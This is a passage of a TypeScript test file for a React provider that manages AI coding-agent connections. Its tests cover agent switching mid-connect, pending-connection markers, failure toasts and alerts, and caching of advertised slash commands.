    expect(conn().steeredMessageIds).toEqual([])
  })

  it("starts each turn with no adoptions carried over", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "first turn", "delivered"))
    expect(conn().steeredMessageIds).toEqual(["n1"])

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(conn().steeredMessageIds).toEqual([])
    expect(steeringBlocks()).toEqual([])
  })

  it("gives the note its strip back when a snapshot replaces the live message", async () => {
    // A mid-turn re-attach (WS reconnect in server mode) hydrates the backend's
    // live message, which carries no steering block — the wire has no such kind
    // — so the spliced message is gone from the transcript. Holding on to the
    // adoption there would hide the strip for a message that is now rendered
    // NOWHERE, the one failure worse than rendering it twice.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "use the other API", "delivered"))
    expect(conn().steeredMessageIds).toEqual(["n1"])

    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "prompting",
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: {
        id: "lm-server",
        role: "assistant",
        content: [{ type: "text", text: "half one" }],
        startedAt: 0,
      },
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      backgroundOutstanding: 0,
      backgroundTasks: [],
      activeDelegations: [],
      delegatedChildren: [],
      lastError: null,
      eventSeq: 9,
    })
    hydrateSnapshot(handlers, {
      event_seq: 9,
    } as unknown as LiveSessionSnapshot)

    expect(steeringBlocks()).toEqual([])
    expect(conn().steeredMessageIds).toEqual([])
  })
})

describe("connect() is observable while it is still in flight", () => {
  // `acpConnect` does not return until the agent has spawned, handshaken and
  // resumed the session — seconds to a minute for a large historical session.
  // `CONNECTION_CREATED` (the first `status: "connecting"`) only runs after it
  // resolves, so for that whole stretch the connections map is empty and every
  // consumer read `null` = "idle, nothing in flight". The pending marker is
  // what closes that gap.
  it("publishes a pending marker before the backend call and clears it after", async () => {
    await mountProvider()
    let resolveConnect: (id: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<string>((res) => {
          resolveConnect = res
        })
    )

    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })

    // Mid-flight: still no entry, but the key is demonstrably connecting —
    // and it names the agent + cwd, so a status chip has something to show.
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnectPending(TAB)).toEqual({
      agentType: "claude_code",
      workingDir: "/tmp/x",
    })

    await act(async () => {
      resolveConnect("spawned-conn")
      await connectPromise
    })

    // The entry has taken over as the source of truth, so the marker retires.
    expect(h.store!.getConnection(TAB)?.status).toBe("connecting")
    expect(h.store!.getConnectPending(TAB)).toBeUndefined()
  })

  it("clears the marker when the connect fails, leaving no phantom `connecting`", async () => {
    await mountProvider()
    // The preflight rejection path: the agent is not installed, so connect()
    // throws before it ever reaches the backend.
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: null,
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x").catch(() => {})
    })

    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnectPending(TAB)).toBeUndefined()
  })

  it("wakes the key's subscribers so a mounted surface re-renders on it", async () => {
    await mountProvider()
    const notifications: string[] = []
    const unsub = h.store!.subscribeKey(TAB, () =>
      notifications.push(
        h.store!.getConnectPending(TAB) ? "pending" : "not-pending"
      )
    )
    let resolveConnect: (id: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<string>((res) => {
          resolveConnect = res
        })
    )

    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    expect(notifications[0]).toBe("pending")

    await act(async () => {
      resolveConnect("spawned-conn")
      await connectPromise
    })
    unsub()
    expect(notifications).toContain("not-pending")
  })
})

describe("a switch that lands while another agent is still connecting", () => {
  // The composer's agent row stays clickable for the whole `connecting`
  // window, so a second pick can arrive while the first agent is still
  // spawning. The user asked for the NEWEST one: `connect()` must park that
  // request, kill what the abandoned attempt spawned, and never let it reach
  // the store — otherwise a stale agent claims the tab and the switch the user
  // watched happen silently reverts.
  it("kills the abandoned spawn and runs the agent picked last", async () => {
    await mountProvider()
    const spawns: Array<() => void> = []
    h.acpConnect.mockImplementation(
      (agentType: string) =>
        new Promise<string>((res) => {
          spawns.push(() => res(`${agentType}-conn`))
        })
    )

    let first: Promise<void> | undefined
    let second: Promise<void> | undefined
    await act(async () => {
      first = h.actions!.connect(TAB, "claude_code", "/tmp/x")
      await h.actions!.connect(TAB, "codex", "/tmp/x")
      second = h.actions!.connect(TAB, "gemini", "/tmp/x")
    })

    // Parked, not racing: exactly one agent is being spawned.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.acpConnect.mock.calls[0]![0]).toBe("claude_code")
    expect(h.store!.getConnectPending(TAB)?.agentType).toBe("gemini")

    await act(async () => {
      spawns[0]!()
      await first
    })
    await act(async () => {})

    // The abandoned attempt is torn down and never registered...
    expect(h.acpDisconnect).toHaveBeenCalledWith("claude_code-conn")
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    // ...and the newest request is the one actually connecting now.
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.acpConnect.mock.calls[1]![0]).toBe("gemini")

    await act(async () => {
      spawns[1]!()
      await second
    })

    expect(h.store!.getConnection(TAB)?.agentType).toBe("gemini")
  })

  it("replaces a registered connection before its startup finishes", async () => {
    await mountProvider()
    h.acpConnect
      .mockResolvedValueOnce("starting-claude")
      .mockResolvedValueOnce("starting-codex")
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    // No connected event has arrived from the first agent's handshake.
    expect(h.store!.getConnection(TAB)?.status).toBe("connecting")

    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("starting-claude")
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.store!.getConnection(TAB)?.agentType).toBe("codex")
    expect(h.store!.getConnection(TAB)?.status).toBe("connecting")
  })

  it("does not notify a failed preflight for a choice the user replaced", async () => {
    await mountProvider()
    let rejectStatus!: (error: Error) => void
    h.acpGetAgentStatus.mockImplementationOnce(
      () =>
        new Promise((_resolve, reject) => {
          rejectStatus = reject
        })
    )
    let first: Promise<void> | undefined
    await act(async () => {
      first = h.actions!.connect(TAB, "claude_code", "/tmp/x")
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    await act(async () => {
      rejectStatus(new Error("old agent configuration failed"))
      await first
    })

    expect(h.store!.getConnection(TAB)?.agentType).toBe("codex")
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.toastError).not.toHaveBeenCalled()
  })
})

describe("connect failures land on the surface that asked", () => {
  // A failed connect never produces a store entry, so its reason used to go
  // only to the status-bar alerts — for a saved conversation the ONLY place it
  // showed. It is a notification now (a toast, kept in the alert list) with
  // the fix beside it, and it is published per key for that surface's
  // connection-status heart.

  /** The toast options a notification was raised with. */
  function toastOptions(call: unknown[] | undefined) {
    return call?.[1] as {
      id: string
      description?: string
      action?: { label: string; onClick: () => void }
      cancel?: { label: string; onClick: () => void }
    }
  }

  it("records a blocked agent together with its settings fix", async () => {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: null,
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toThrow()
    })

    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "claude_code",
      title: "blocked.adapterMissing",
      detail: null,
      opensAgentSettings: true,
    })
    // The preflight stops it before anything is spawned.
    expect(h.acpConnect).not.toHaveBeenCalled()

    // Notified once, with the way out: the settings page first, a retry second.
    expect(h.toastError).toHaveBeenCalledTimes(1)
    expect(h.toastError.mock.calls[0][0]).toBe("blocked.adapterMissing")
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.id).toBe(`acp-connect:${TAB}`)
    expect(options.action?.label).toBe("actions.openAgentsSettings")
    expect(options.cancel?.label).toBe("actions.retry")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "claude_code",
    })

    // The alert list keeps the lasting fix — not the retry, which acts on the
    // moment and would outlive it there.
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    const alert = h.recordAlert.mock.calls[0][0]
    expect(alert).toMatchObject({
      key: `acp-connect:${TAB}`,
      level: "error",
      message: "blocked.adapterMissing",
    })
    expect(
      alert.actions.map((action: { label: string }) => action.label)
    ).toEqual(["actions.openAgentsSettings"])
  })

  it("records a spawn failure with its reason, and retires it on the next attempt", async () => {
    h.acpConnect.mockRejectedValueOnce(new Error("spawn claude ENOENT"))
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toThrow("spawn claude ENOENT")
    })
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "claude_code",
      title: "connectFailedTitle",
      detail: "spawn claude ENOENT",
      opensAgentSettings: false,
    })
    expect(h.toastError).toHaveBeenCalledWith(
      "connectFailedTitle",
      expect.objectContaining({ description: "spawn claude ENOENT" })
    )

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")
    // The toast that reported it no longer says what is true.
    expect(h.toastDismiss).toHaveBeenCalledWith(`acp-connect:${TAB}`)
  })

  it("retries from the toast only while that failure is still the latest", async () => {
    h.acpConnect.mockRejectedValue(new Error("boom"))
    await mountProvider()
    const failOnce = async () => {
      h.toastError.mockClear()
      await act(async () => {
        await expect(
          h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
        ).rejects.toThrow("boom")
      })
      expect(h.store!.getConnectError(TAB)).toBeDefined()
      const options = toastOptions(h.toastError.mock.calls[0])
      // Not a settings problem: Retry is the one way out, so it leads.
      expect(options.action?.label).toBe("actions.retry")
      expect(options.cancel).toBeUndefined()
      expect(options.description).toBe("boom")
      return options.action!.onClick
    }

    const retry = await failOnce()
    h.acpConnect.mockClear()
    await act(async () => {
      retry()
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    // Once the surface lets go, the failure is retired — and a click on the
    // toast it left behind must not spawn an agent for a tab that is gone.
    const stale = await failOnce()
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    h.acpConnect.mockClear()
    await act(async () => {
      stale()
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
  })
})

// Everything an agent session reports that is NEWS is a notification — a
// toast, kept in the status-bar alert list — and never a strip under the
// composer (that dock is kept for progress: the retry line and the in-flight
// retry incidents). These pin how the AIR lane is told.
describe("AIR session failures are told as notifications", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  let seq = 0
  function emit(handlers: AttachHandlers, event: Record<string, unknown>) {
    seq += 1
    emitAcpEvent(handlers, {
      seq,
      connection_id: "spawned-conn",
      ...event,
    } as unknown as EventEnvelope)
  }
  function startTurn(handlers: AttachHandlers) {
    emit(handlers, { type: "status_changed", status: "prompting" })
  }
  function failure(overrides: Record<string, unknown> = {}) {
    return {
      id: "t1:error",
      revision: 1,
      category: "access",
      severity: "error",
      title: "Authentication required.",
      actions: ["login"],
      ...overrides,
    }
  }
  function toastOptions(call: unknown[] | undefined) {
    return call?.[1] as {
      id: string
      description?: string
      action?: { label: string; onClick: () => void }
      cancel?: { label: string; onClick: () => void }
    }
  }

  beforeEach(() => {
    seq = 0
  })

  it("gives a lone authRequired verdict its own Sign in button", async () => {
    // claude-agent-acp 0.82.0 / codex-acp 2.0.0 refuse a signed-out prompt with
    // ACP's `authRequired` ALONE — no AIR `access` record, whose button was
    // the only way to reach the agent's settings from the notification.
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: null,
    })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.action?.label).toBe("action.login")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "claude_code",
    })
    // Kept in the alert list too: it opens settings, which works from anywhere.
    const alert = h.recordAlert.mock.calls[0][0]
    expect(
      alert.actions.map((action: { label: string }) => action.label)
    ).toEqual(["action.login"])
  })

  it("gives no Sign in button to a verdict that is not about credentials", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      details: null,
    })
    expect(toastOptions(h.toastError.mock.calls[0]).action).toBeUndefined()
  })

  it("tells an advisory once — a re-publish of the same words is not news", async () => {
    const handlers = await connectOwner()
    const advisory = failure({
      id: "adv-1",
      category: "unknown",
      severity: "warning",
      title: "Model fallback",
      details: "Switched to claude-sonnet.",
      actions: [],
    })
    emit(handlers, { type: "session_failure", record: advisory })
    emit(handlers, {
      type: "session_failure",
      record: { ...advisory, revision: 2 },
    })

    expect(h.toastWarning).toHaveBeenCalledTimes(1)
    expect(h.toastWarning).toHaveBeenCalledWith(
      "noticeTitle",
      expect.objectContaining({
        id: "acp-failure:spawned-conn:adv-1",
        description: "Switched to claude-sonnet.",
      })
    )
    expect(h.tCalls).toContainEqual([
      "noticeTitle",
      { agent: "Claude Code", title: "Model fallback" },
    ])
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: "acp-failure:spawned-conn:adv-1",
      level: "warning",
      message: "noticeTitle",
      detail: "Switched to claude-sonnet.",
    })
  })

  it("never tells a retry incident — the dock draws that one live", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({
        severity: "warning",
        category: "connection",
        title: "Reconnecting... 1/5",
        actions: [],
      }),
    })
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)!.sessionFailures).toHaveLength(1)
  })

  it("tells a terminal failure with its sign-in button, in the toast and the list", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.id).toMatch(/^acp-turn-failure:spawned-conn:/)
    expect(options.action?.label).toBe("action.login")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "claude_code",
    })

    const alert = h.recordAlert.mock.calls[0][0]
    expect(alert).toMatchObject({ key: options.id, level: "error" })
    expect(
      alert.actions.map((action: { label: string }) => action.label)
    ).toEqual(["action.login"])
  })

  it("offers retry / new session only while the conversation view answers them", async () => {
    const handlers = await connectOwner()
    const record = failure({
      category: "connection",
      title: "The connection to Claude was lost.",
      actions: ["retry", "new_session"],
    })

    // No view registered: those buttons would do nothing, so there are none.
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record })
    expect(toastOptions(h.toastError.mock.calls[0]).action).toBeUndefined()

    const handler = vi.fn()
    let unregister = () => {}
    act(() => {
      unregister = h.actions!.registerSessionFailureActions(TAB, handler)
    })
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: { ...record, revision: 2 },
    })
    const options = toastOptions(h.toastError.mock.calls[1])
    expect(options.action?.label).toBe("action.retry")
    expect(options.cancel?.label).toBe("action.newSession")
    act(() => options.action!.onClick())
    expect(handler).toHaveBeenCalledWith("retry")
    act(() => options.cancel!.onClick())
    expect(handler).toHaveBeenCalledWith("new_session")
    // They act on the moment — the alert list never carries them.
    expect(h.recordAlert.mock.calls[1][0]).not.toHaveProperty("actions")

    // Once the view is gone, a click on the toast it left behind is inert.
    handler.mockClear()
    act(() => unregister())
    act(() => options.action!.onClick())
    expect(handler).not.toHaveBeenCalled()
  })

  it("tells one failed turn once — the typed record first, then codeg's verdict", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: "stderr (this turn, last 1 lines):\n  401",
    })

    // One toast: the typed account, with its button.
    expect(h.toastError).toHaveBeenCalledTimes(1)
    const key = toastOptions(h.toastError.mock.calls[0]).id
    // One entry: the verdict only lends it its evidence.
    const alerts = h.recordAlert.mock.calls.map(([alert]) => alert)
    expect(alerts.map((alert) => alert.key)).toEqual([key, key])
    expect(alerts[1]).toMatchObject({
      message: "noticeTitle",
      evidence: "stderr (this turn, last 1 lines):\n  401",
    })
    expect(
      alerts[1].actions.map((action: { label: string }) => action.label)
    ).toEqual(["action.login"])
    // The session's error still says what happened, for the status popover.
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedAuthRequired"
    )
  })

  it("tells one failed turn once — codeg's verdict first, then the typed record", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      details: "stderr tail",
    })
    emit(handlers, { type: "session_failure", record: failure() })

    // The typed record UPDATES the toast on screen (same id) with its wording
    // and button, instead of raising a second one.
    expect(h.toastError).toHaveBeenCalledTimes(2)
    const [first, second] = h.toastError.mock.calls
    expect(first[0]).toBe("backendErrors.turnFailedEmpty")
    expect(second[0]).toBe("noticeTitle")
    expect(toastOptions(second).id).toBe(toastOptions(first).id)
    expect(toastOptions(second).action?.label).toBe("action.login")
    // …and replaces the list entry, keeping the verdict's evidence.
    const last = h.recordAlert.mock.calls[1][0]
    expect(last).toMatchObject({
      key: toastOptions(first).id,
      message: "noticeTitle",
      evidence: "stderr tail",
    })
  })

  it("tells two failures of one turn apart, and joins the verdict to the latest", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({ id: "a", title: "Transport lost." }),
    })
    emit(handlers, {
      type: "session_failure",
      record: failure({ id: "b", title: "Authentication required." }),
    })
    // Neither overwrites the other: two toasts, two entries.
    const [first, second] = h.toastError.mock.calls
    expect(toastOptions(second).id).not.toBe(toastOptions(first).id)

    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: "stderr tail",
    })
    // The verdict raises nothing new; it lends its evidence to the latest.
    expect(h.toastError).toHaveBeenCalledTimes(2)
    const last =
      h.recordAlert.mock.calls[h.recordAlert.mock.calls.length - 1][0]
    expect(last).toMatchObject({
      key: toastOptions(second).id,
      evidence: "stderr tail",
    })
  })

  it("updates a failure's notification in place when its record is revised", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })
    emit(handlers, {
      type: "session_failure",
      record: failure({ revision: 2, details: "Your session expired." }),
    })
    const [first, second] = h.toastError.mock.calls
    expect(toastOptions(second).id).toBe(toastOptions(first).id)
    expect(toastOptions(second).description).toBe("Your session expired.")
  })

  it("keeps one failure one notification when another surface on its connection closes", async () => {
    // The owner's tab and a canvas card share the connection. Closing the card
    // must not cut the failed turn in two — a second toast for its verdict.
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const owner = latestAttachHandlers()
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 0,
    })
    await act(async () => {
      await h.actions!.connect(
        "canvas-7",
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })
    expect(h.store!.getConnection("canvas-7")?.isViewer).toBe(true)

    startTurn(owner)
    emit(owner, { type: "session_failure", record: failure() })
    await act(async () => {
      await h.actions!.disconnect("canvas-7")
    })
    emit(owner, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: "stderr tail",
    })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const alerts = h.recordAlert.mock.calls.map(([alert]) => alert)
    expect(new Set(alerts.map((alert) => alert.key)).size).toBe(1)
    // The verdict still joined it — it was not dropped.
    expect(alerts[alerts.length - 1]).toMatchObject({ evidence: "stderr tail" })
    // …and the toast stays: the owner is still looking at that failure.
    expect(h.toastDismiss).not.toHaveBeenCalled()
  })

  it("retires a connection's failure toasts when its owner lets go, viewers or not", async () => {
    // The owner's teardown kills the agent: the failure's toast and its
    // buttons are over even while a viewer surface is still attached.
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const owner = latestAttachHandlers()
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 0,
    })
    await act(async () => {
      await h.actions!.connect(
        "canvas-7",
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })

    startTurn(owner)
    emit(owner, { type: "session_failure", record: failure() })
    const key = toastOptions(h.toastError.mock.calls[0]).id
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.toastDismiss).toHaveBeenCalledWith(key)
  })

  it("retires a failed turn's toast and disarms its buttons when the next prompt starts", async () => {
    // Clicking the old toast's Retry after the user moved on would re-send
    // whatever the LATEST prompt is — the turn that is running now.
    const handlers = await connectOwner()
    const handler = vi.fn()
    act(() => {
      h.actions!.registerSessionFailureActions(TAB, handler)
    })
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({ actions: ["retry"] }),
    })
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.action?.label).toBe("action.retry")

    startTurn(handlers)
    expect(h.toastDismiss).toHaveBeenCalledWith(options.id)
    act(() => options.action!.onClick())
    expect(handler).not.toHaveBeenCalled()
  })

  it("starts a new notification with the next prompt", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({ revision: 2 }),
    })
    const [first, second] = h.toastError.mock.calls
    expect(toastOptions(second).id).not.toBe(toastOptions(first).id)
  })

  it("tells a viewer what happened, without the owner's recovery buttons", async () => {
    // A viewer watches another client's session; recovering it is the owner's
    // call (the same gate as goal control).
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 5,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.isViewer).toBe(true)

    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "owner-conn",
      type: "session_failure",
      record: failure(),
    } as unknown as EventEnvelope)

    expect(h.toastError).toHaveBeenCalledTimes(1)
    expect(toastOptions(h.toastError.mock.calls[0]).action).toBeUndefined()
    expect(h.recordAlert.mock.calls[0][0]).not.toHaveProperty("actions")
  })

  it("heads a failure passed through whole with its first line", async () => {
    // codex titles a failure record with the upstream error message itself,
    // body and all.
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({
        category: "service",
        title: 'unexpected status 503: {\n  "error": "overloaded"\n}',
        details: "Try again later.",
        actions: [],
      }),
    })
    expect(h.tCalls).toContainEqual([
      "noticeTitle",
      { agent: "Claude Code", title: "unexpected status 503: {" },
    ])
    expect(toastOptions(h.toastError.mock.calls[0]).description).toBe(
      '"error": "overloaded"\n}\nTry again later.'
    )
  })

  it("does not re-announce failures replayed after a reconnect", async () => {
    const handlers = await connectOwner()
    act(() => {
      handlers.onReplay(
        [
          {
            seq: 1,
            connection_id: "spawned-conn",
            type: "session_failure",
            record: failure(),
          } as unknown as EventEnvelope,
        ],
        1
      )
    })
    // The store caught up…
    expect(h.store!.getConnection(TAB)!.sessionFailures).toHaveLength(1)
    // …without a burst of stale notifications.
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })
})

describe("AcpConnectionsProvider remembers advertised commands", () => {
  const REVIEW = { name: "review", description: "Review the diff" }
  const INIT = { name: "init", description: "" }

  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("files a list the agent advertises under the connection's own agent and cwd", async () => {
    const handlers = await connectOwner()
    expect(h.rememberAdvertisedCommands).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [REVIEW, INIT],
    })
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [REVIEW, INIT]
    )

    // The same list again changes nothing on the connection, so there is
    // nothing new to file either.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [REVIEW, INIT],
    })
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)

    // A changed list replaces it, an empty one included: that is an answer.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [],
    })
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(2)
    expect(h.rememberAdvertisedCommands).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      []
    )
  })

  // claude-agent-acp 0.99.1 sends the list again once it has read Claude
  // Code's skill list: the same commands, only their skill marks added.
  it("takes a list that differs only in its skill marks", async () => {
    const handlers = await connectOwner()
    const SIMPLIFY = { name: "simplify", description: "Review the code" }
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [REVIEW, SIMPLIFY],
    })
    const read = [
      { ...REVIEW, skill: true, skill_path: "/p/review/SKILL.md" },
      { ...SIMPLIFY, skill: true },
    ]
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: read,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual(read)

    // A path alone changing is a change too.
    const moved = [
      { ...REVIEW, skill: true, skill_path: "/q/review/SKILL.md" },
      { ...SIMPLIFY, skill: true },
    ]
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: moved,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual(moved)

    // The same marks again, spelled with the absent keys explicit, are not.
    const kept = h.store!.getConnection(TAB)!.availableCommands
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [
        { ...REVIEW, skill: true, skill_path: "/q/review/SKILL.md" },
        { ...SIMPLIFY, skill: true, skill_path: null },
      ],
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toBe(kept)
  })

  it("files the list a snapshot carries, which is the only copy after a refresh", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [REVIEW],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      connection_id: "spawned-conn",
      conversation_id: null,
      folder_id: null,
      status: "connected",
      external_id: null,
      live_message: null,
      active_tool_calls: [],
      pending_permission: null,
      pending_question: null,
      pending_user_message: null,
      active_delegations: [],
      feedback: [],
      feedback_tool_available: false,
      modes: null,
      current_mode: null,
      config_options: null,
      prompt_capabilities: null,
      usage: null,
      fork_supported: false,
      available_commands: [REVIEW],
      selectors_ready: false,
      config_stale: false,
      config_stale_kind: null,
      event_seq: 5,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([REVIEW])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [REVIEW]
    )
  })

  it("files the list a stale snapshot fills in, when the connection had none", async () => {
    const handlers = await connectOwner()
    // A later event moves the cursor past the snapshot's seq, so the hydrate
    // takes the stale branch, which still fills a list the connection lacks.
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
